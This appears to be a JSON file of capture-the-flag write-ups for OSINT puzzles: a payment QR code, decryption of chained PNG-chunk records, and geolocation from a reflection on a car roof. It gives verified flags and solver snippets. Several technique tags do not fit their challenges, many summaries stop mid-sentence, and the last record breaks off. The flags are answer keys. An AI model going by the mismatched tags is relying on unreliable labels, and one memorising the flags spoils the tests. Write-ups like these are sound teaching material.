    "slug": "greedy-admins",
    "title": "Greedy Admins",
    "category": "OSINT",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{make.me.richh@fam}",
    "techniques": [
      "ELF / Binary RE",
      "Heap / ROP Pwn",
      "Geolocation / OSINT"
    ],
    "summary": "Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accurate hint >",
    "objective": "Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accurate hint > - 20 — the flag > > Maybe they are greedy. Maybe the till has been empty all along, and all they ever wanted was for you to look up from it. > > What leaves your hand does not come back.",
    "triage": "Points: 150 Author: Jack Sparrow Category: Miscellaneous Recovery status: Requires Manual Verification",
    "approach": "#### Challenge Overview The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The QR code contains a UPI payment URI. The name-removal clue indicates that the family name should be removed from the username while preserving the rest of the handle exactly. The challenge explicitly warns that money is non-refundable. The investigation did not require or involve making a payment.",
    "keySteps": [
      "Greedy Admins?: Points: 150 Author: Jack Sparrow Category: Miscellaneous Recovery status: Requires Manual Verification",
      "Challenge Description: > Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accur",
      "Solution: #### Challenge Overview The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The Q",
      "Missing Information: The following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloade"
    ],
    "codeSnippet": "Decoded payload:\nupi://pay?pa=singh.make.me.richh@fam\n\nRemove the family-name prefix:\nsingh.make.me.richh@fam\n^^^^^^\n       └─ remove prefix and separator\n\nRemaining handle:\nmake.me.richh@fam",
    "takeaway": "The following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloaded image, if different from the supplied image. 3.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "ELF / Binary RE",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Greedy Admins"
      }
    ],
    "markdown": "# Greedy Admins\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** ELF / Binary RE, Heap / ROP Pwn, Geolocation / OSINT\n\n## Challenge Description\n> Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accurate hint >\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/OSINT/Greedy Admins/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Greedy%20Admins)\n- **Key Artifacts:** `flag_candidate.txt`, `send_money_get_flag.jpeg`, `solve.py`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nEverything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accurate hint > - 20 — the flag > > Maybe they are greedy. Maybe the till has been empty all along, and all they ever wanted was for you to look up from it. > > What leaves your hand does not come back.\n\n**Recon & Observations:** Points: 150 Author: Jack Sparrow Category: Miscellaneous Recovery status: Requires Manual Verification\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The QR code contains a UPI payment URI. The name-removal clue indicates that the family name should be removed from the username while preserving the rest of the handle exactly. The challenge explicitly warns that money is non-refundable. The investigation did not require or involve making a payment.\n\n1. Greedy Admins?: Points: 150 Author: Jack Sparrow Category: Miscellaneous Recovery status: Requires Manual Verification\n2. Challenge Description: > Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accur\n3. Solution: #### Challenge Overview The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The Q\n4. Missing Information: The following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloade\n\n## Key Commands / Script\n```python\nDecoded payload:\nupi://pay?pa=singh.make.me.richh@fam\n\nRemove the family-name prefix:\nsingh.make.me.richh@fam\n^^^^^^\n       └─ remove prefix and separator\n\nRemaining handle:\nmake.me.richh@fam\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{make.me.richh@fam}\n```\n\n## Takeaway\nThe following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloaded image, if different from the supplied image. 3.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Greedy%20Admins",
    "artifactLabel": "artifacts/OSINT/Greedy Admins/",
    "artifactFiles": [
      "flag_candidate.txt",
      "send_money_get_flag.jpeg",
      "solve.py",
      "solver-output.txt"
    ]
  },
  {
    "id": "osint-jackson-s-lost-patrol-osint",
    "slug": "jackson-s-lost-patrol-osint",
    "title": "Jackson's Lost Patrol (OSINT)",
    "category": "OSINT",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{7h3_5n0w_k3p7_0ur_53cr37}",
    "techniques": [
      "LSB / Stego",
      "SAT / Z3 Solver"
    ],
    "summary": "Approach-First Cartographic & Cryptographic Forensics: Modular Affine Panel Calibration, D4 Plate-to-Atlas Alignment & 16-Bulletin Chained aSTr Decryption",
    "objective": "Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate: Stage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors,...",
    "triage": "3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption Parsing PNG chunks in Jacksons_Lost_Patrol.png reveals a Survey tEXt JSON chunk and a binary caPT archive. The Survey header defines modulus M = 31, a terrain palette, 5 anchor_colors, and 6 panels (each 31×31).",
    "approach": "Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate: Stage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors, match 54 sightings under D4, and decrypt inner.png (1910×1280).",
    "keySteps": [
      "Approach-First Methodology & Architecture: Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png).",
      "Step-by-Step Technical Walkthrough: 3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption",
      "Visual Evidence & 3-Stage Pipeline Diagram: Figure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "LSB / Stego",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "SAT / Z3 Solver",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Jackson's Lost Patrol (OSINT)"
      }
    ],
    "markdown": "# Jackson's Lost Patrol (OSINT)\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** LSB / Stego, SAT / Z3 Solver\n\n## Challenge Description\n> Approach-First Cartographic & Cryptographic Forensics: Modular Affine Panel Calibration, D4 Plate-to-Atlas Alignment & 16-Bulletin Chained aSTr Decryption\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/OSINT/jacksons-lost-patrol/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/jacksons-lost-patrol)\n- **Key Artifacts:** `Jacksons_Lost_Patrol.png`, `align_plates.py`, `align_plates_exact.py`, `ans_01.txt`, `ans_02.txt`\n\n## Challenge Overview & Key Insight\nJackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate: Stage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors,...\n\n**Recon & Observations:** 3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption Parsing PNG chunks in Jacksons_Lost_Patrol.png reveals a Survey tEXt JSON chunk and a binary caPT archive. The Survey header defines modulus M = 31, a terrain palette, 5 anchor_colors, and 6 panels (each 31×31).\n\n## Step-by-Step Approach / Exploit / Math\nJackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate: Stage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors, match 54 sightings under D4, and decrypt inner.png (1910×1280).\n\n1. Approach-First Methodology & Architecture: Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png).\n2. Step-by-Step Technical Walkthrough: 3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption\n3. Visual Evidence & 3-Stage Pipeline Diagram: Figure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain.\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_5n0w_k3p7_0ur_53cr37}\n```\n\n## Takeaway\nFigure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/jacksons-lost-patrol",
    "artifactLabel": "artifacts/OSINT/jacksons-lost-patrol/",
    "artifactFiles": [
      "Jacksons_Lost_Patrol.png",
      "align_plates.py",
      "align_plates_exact.py",
      "ans_01.txt",
      "ans_02.txt"
    ]
  },
  {
    "id": "osint-overlook-milepost",
    "slug": "overlook-milepost",
    "title": "Overlook Milepost",
    "category": "OSINT",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{7h3_r04d_83nd5_70w4rd_h0m3}",
    "techniques": [
      "RSA",
      "Reed-Solomon / ECC",
      "RANSAC",
      "LSB / Stego"
    ],
    "summary": "A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some readings confl",
    "objective": "A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some readings conflict with one another. The map may still reveal where the missing scouts stopped and what they recovered at those locations.",
    "triage": "Analyzed provided OSINT artifacts.",
    "approach": "#### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solving the four charts yields a SHA-256 native token that unlocks the first page of a 20-page encrypted chain (`notebook`). Each decrypted JSON note presents a self-contained combinatorial, geometric, or data-recovery problem whose exact canonical answer string derives the key for the next page.",
    "keySteps": [
      "1. Overlook Milepost: Points: 100 Author: `jasuskixd`",
      "Challenge Description: > A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some read",
      "Solution: #### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solv",
      "C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2. Official Challenge"
    ],
    "codeSnippet": "import json, hashlib, hmac, struct, base64, zlib\nfrom pathlib import Path\n\nSCRATCH = Path('/home/gulshan-yadav/.gemini/antigravity/brain/30eaf175-bd2a-4080-ad7b-2d44d7341682/scratch')\nSURVEY = json.load(open(SCRATCH / 'survey.json'))\nSALT = bytes.fromhex(SURVEY['notebook']['salt'])\nPAGES = SURVEY['notebook']['pages']\n\ndef decrypt_page(n, prev_answer):\n    page = PAGES[n-1]\n    assert page['number'] == n\n    key = hashlib.sha256(prev_answer.encode('utf-8') + SALT).digest()\n    body = base64.b64decode(page['body'])\n    stream = bytearray()\n    counter = 0\n    while len(stream) < len(body):\n        stream.extend(hmac.new(key, struct.pack('>HI', n, counter), hashlib.sha256).digest())\n        counter += 1\n    raw = bytes(b ^ s for b, s in zip(body, stream))\n    plain = zlib.decompress(raw)\n    assert hashlib.sha256(plain).hexdigest() == page['sha256'], f\"sha256 mismatch on page {n}\"\n    txt = plain.decode('utf-8')\n    (SCRATCH / f'page{n}.txt').write_text(txt)\n    return txt",
    "takeaway": "1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Overlook Milepost"
      }
    ],
    "markdown": "# Overlook Milepost\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** RSA, Reed-Solomon / ECC, RANSAC, LSB / Stego\n\n## Challenge Description\n> A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some readings confl\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/OSINT/Overlook Milepost/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Overlook%20Milepost)\n- **Key Artifacts:** `Overlook_Milepost.png`, `inspect_artifact.py`, `inspection-output.txt`, `map-output.txt`, `solve_map.py`\n\n## Challenge Overview & Key Insight\nA Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some readings conflict with one another. The map may still reveal where the missing scouts stopped and what they recovered at those locations.\n\n**Recon & Observations:** Analyzed provided OSINT artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solving the four charts yields a SHA-256 native token that unlocks the first page of a 20-page encrypted chain (`notebook`). Each decrypted JSON note presents a self-contained combinatorial, geometric, or data-recovery problem whose exact canonical answer string derives the key for the next page.\n\n1. 1. Overlook Milepost: Points: 100 Author: `jasuskixd`\n2. Challenge Description: > A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some read\n3. Solution: #### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solv\n4. C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2. Official Challenge\n\n## Key Commands / Script\n```python\nimport json, hashlib, hmac, struct, base64, zlib\nfrom pathlib import Path\n\nSCRATCH = Path('/home/gulshan-yadav/.gemini/antigravity/brain/30eaf175-bd2a-4080-ad7b-2d44d7341682/scratch')\nSURVEY = json.load(open(SCRATCH / 'survey.json'))\nSALT = bytes.fromhex(SURVEY['notebook']['salt'])\nPAGES = SURVEY['notebook']['pages']\n\ndef decrypt_page(n, prev_answer):\n    page = PAGES[n-1]\n    assert page['number'] == n\n    key = hashlib.sha256(prev_answer.encode('utf-8') + SALT).digest()\n    body = base64.b64decode(page['body'])\n    stream = bytearray()\n    counter = 0\n    while len(stream) < len(body):\n        stream.extend(hmac.new(key, struct.pack('>HI', n, counter), hashlib.sha256).digest())\n        counter += 1\n    raw = bytes(b ^ s for b, s in zip(body, stream))\n    plain = zlib.decompress(raw)\n    assert hashlib.sha256(plain).hexdigest() == page['sha256'], f\"sha256 mismatch on page {n}\"\n    txt = plain.decode('utf-8')\n    (SCRATCH / f'page{n}.txt').write_text(txt)\n    return txt\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_r04d_83nd5_70w4rd_h0m3}\n```\n\n## Takeaway\n1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Overlook%20Milepost",
    "artifactLabel": "artifacts/OSINT/Overlook Milepost/",
    "artifactFiles": [
      "Overlook_Milepost.png",
      "inspect_artifact.py",
      "inspection-output.txt",
      "map-output.txt",
      "solve_map.py"
    ]
  },
  {
    "id": "osint-sable-waypoint",
    "slug": "sable-waypoint",
    "title": "Sable Waypoint",
    "category": "OSINT",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{sable_waypoint_8b7d50e9025cd3bed12be7d41c92d9e6}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the route she took",
    "objective": "Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the route she took. > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Sable_Waypoint.png` (`1,335,404` bytes, `1910×1280` RGB PNG; SHA-256: `d17d88c6272a1f9e4b23a4f56000b9afc782bc604d3ee38a95d9933f14b427d4`) - Originally uploaded to chat as a...",
    "triage": "Analyzed provided OSINT artifacts.",
    "approach": "#### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×11` colored sub-plates (`A`–`F`) contain numbered waypoints (`01`–`16`). Matching each plate against a `96×96` colored character Atlas yields 3 candidate placements per plate (1 true location + 2 decoys).",
    "keySteps": [
      "Challenge Description: > Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the rout",
      "Solution: #### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×",
      "C. Missing Information: 2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c \"...\"` invocations rather than saved as separate `.py` files on disk (thou"
    ],
    "codeSnippet": "import hashlib\nimport json\nimport os\nimport re\nimport struct\nimport zlib\n\nPNG_PATH = os.path.join(os.path.dirname(__file__), \"Sable_Waypoint.png\")\nCACHE_DIR = os.path.join(os.path.dirname(__file__), \"records\")\nDISPATCH = \"DISPATCH-5F3100691AD21B69D9C9035F8BB05A2953848C23088A9C43\"\nDOMAIN = b\"SW\"\n\n\ndef load_astr():\n    raw = open(PNG_PATH, \"rb\").read()\n    pos = 8\n    chunks = {}\n    while pos < len(raw):\n        ln = struct.unpack(\">I\", raw[pos : pos + 4])[0]\n        ctype = raw[pos + 4 : pos + 8]\n        data = raw[pos + 8 : pos + 8 + ln]\n        pos += 12 + ln\n        if ctype == b\"aSTr\":\n            seq = struct.unpack(\">I\", data[:4])[0]\n            chunks[seq] = data[4:]\n        elif ctype == b\"IEND\":\n            break\n    return chunks\n\n\ndef decrypt_record(seq, previous, chunks=None):\n    if chunks is None:\n        chunks = load_astr()\n    ct = chunks[seq]\n    key = hashlib.shake_256(DOMAIN + struct.pack(\">I\", seq) + previous.encode(\"utf-8\")).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, key))\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c \"...\"` invocations rather than saved as separate `.py` files on disk (though `chain.py`, all 55 `rec_XXX.html` files, and all 54 `ans_XXX.txt` files are...",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Sable Waypoint"
      }
    ],
    "markdown": "# Sable Waypoint\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the route she took\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/OSINT/Sable Waypoint/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Sable%20Waypoint)\n- **Key Artifacts:** `Sable_Waypoint.png`, `dispatch-output.txt`, `inspection-output.txt`, `matching-output.txt`, `solve_atlas.py`\n\n## Challenge Overview & Key Insight\nSable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the route she took. > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Sable_Waypoint.png` (`1,335,404` bytes, `1910×1280` RGB PNG; SHA-256: `d17d88c6272a1f9e4b23a4f56000b9afc782bc604d3ee38a95d9933f14b427d4`) - Originally uploaded to chat as a...\n\n**Recon & Observations:** Analyzed provided OSINT artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×11` colored sub-plates (`A`–`F`) contain numbered waypoints (`01`–`16`). Matching each plate against a `96×96` colored character Atlas yields 3 candidate placements per plate (1 true location + 2 decoys).\n\n1. Challenge Description: > Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the rout\n2. Solution: #### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×\n3. C. Missing Information: 2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c \"...\"` invocations rather than saved as separate `.py` files on disk (thou\n\n## Key Commands / Script\n```python\nimport hashlib\nimport json\nimport os\nimport re\nimport struct\nimport zlib\n\nPNG_PATH = os.path.join(os.path.dirname(__file__), \"Sable_Waypoint.png\")\nCACHE_DIR = os.path.join(os.path.dirname(__file__), \"records\")\nDISPATCH = \"DISPATCH-5F3100691AD21B69D9C9035F8BB05A2953848C23088A9C43\"\nDOMAIN = b\"SW\"\n\n\ndef load_astr():\n    raw = open(PNG_PATH, \"rb\").read()\n    pos = 8\n    chunks = {}\n    while pos < len(raw):\n        ln = struct.unpack(\">I\", raw[pos : pos + 4])[0]\n        ctype = raw[pos + 4 : pos + 8]\n        data = raw[pos + 8 : pos + 8 + ln]\n        pos += 12 + ln\n        if ctype == b\"aSTr\":\n            seq = struct.unpack(\">I\", data[:4])[0]\n            chunks[seq] = data[4:]\n        elif ctype == b\"IEND\":\n            break\n    return chunks\n\n\ndef decrypt_record(seq, previous, chunks=None):\n    if chunks is None:\n        chunks = load_astr()\n    ct = chunks[seq]\n    key = hashlib.shake_256(DOMAIN + struct.pack(\">I\", seq) + previous.encode(\"utf-8\")).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, key))\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{sable_waypoint_8b7d50e9025cd3bed12be7d41c92d9e6}\n```\n\n## Takeaway\n2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c \"...\"` invocations rather than saved as separate `.py` files on disk (though `chain.py`, all 55 `rec_XXX.html` files, and all 54 `ans_XXX.txt` files are...\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Sable%20Waypoint",
    "artifactLabel": "artifacts/OSINT/Sable Waypoint/",
    "artifactFiles": [
      "Sable_Waypoint.png",
      "dispatch-output.txt",
      "inspection-output.txt",
      "matching-output.txt",
      "solve_atlas.py"
    ]
  },
  {
    "id": "osint-the-forgotten-supply-cache",
    "slug": "the-forgotten-supply-cache",
    "title": "The Forgotten Supply Cache",
    "category": "OSINT",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7_eleven}",
    "techniques": [
      "Heap / ROP Pwn",
      "Geolocation / OSINT"
    ],
    "summary": "OSINT Geolocation: Clean-JPEG Triage, Car-Roof Reflection Inversion & NYC Park Place Multi-Source Triangulation",
    "objective": "The Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM metadata and zero trailing bytes. Because metadata-based pivoting yields nothing, geolocation relies entirely on visual micro-clues: specifically, a vertically inverted reflection on a parked car roof revealing storefront signage ('Salad Box', door number '44'), an...",
    "triage": "Read-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and no post-EOI (0xFFD9) appended payload.",
    "approach": "4.1 Car-Roof Reflection Inversion Inspecting specular reflections across the roof of a parked vehicle in the foreground reveals mirrored storefront lettering and building numbers. Applying a vertical flip (ImageOps.flip) restores upright readability, exposing 'Salad Box' at street number 44. 4.2 Multi-Source NYC Triangulation (OSM, NYC GeoSearch, KartaView 360°)",
    "keySteps": [
      "Executive Summary & Threat/Puzzle Model: The Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM...",
      "Artifact Triage & Container/Filesystem Forensics: Read-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and...",
      "Step-by-Step Technical Walkthrough: 4.1 Car-Roof Reflection Inversion",
      "Visual Evidence & Screenshot Integration: Figure 5.1 — Original Challenge Image (1920×543 JPEG, zero APP/EXIF/XMP/COM segments, zero trailing bytes).",
      "Remediation & Defensive Takeaways: Reflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable..."
    ],
    "codeSnippet": "",
    "takeaway": "Reflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable reflections of opposite-side signage.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Geolocation / OSINT",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Forgotten Supply Cache"
      }
    ],
    "markdown": "# The Forgotten Supply Cache\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Heap / ROP Pwn, Geolocation / OSINT\n\n## Challenge Description\n> OSINT Geolocation: Clean-JPEG Triage, Car-Roof Reflection Inversion & NYC Park Place Multi-Source Triangulation\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nThe Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM metadata and zero trailing bytes. Because metadata-based pivoting yields nothing, geolocation relies entirely on visual micro-clues: specifically, a vertically inverted reflection on a parked car roof revealing storefront signage ('Salad Box', door number '44'), an...\n\n**Recon & Observations:** Read-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and no post-EOI (0xFFD9) appended payload.\n\n## Step-by-Step Approach / Exploit / Math\n4.1 Car-Roof Reflection Inversion Inspecting specular reflections across the roof of a parked vehicle in the foreground reveals mirrored storefront lettering and building numbers. Applying a vertical flip (ImageOps.flip) restores upright readability, exposing 'Salad Box' at street number 44. 4.2 Multi-Source NYC Triangulation (OSM, NYC GeoSearch, KartaView 360°)\n\n1. Executive Summary & Threat/Puzzle Model: The Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM...\n2. Artifact Triage & Container/Filesystem Forensics: Read-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and...\n3. Step-by-Step Technical Walkthrough: 4.1 Car-Roof Reflection Inversion\n4. Visual Evidence & Screenshot Integration: Figure 5.1 — Original Challenge Image (1920×543 JPEG, zero APP/EXIF/XMP/COM segments, zero trailing bytes).\n5. Remediation & Defensive Takeaways: Reflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable...\n\n## Verified 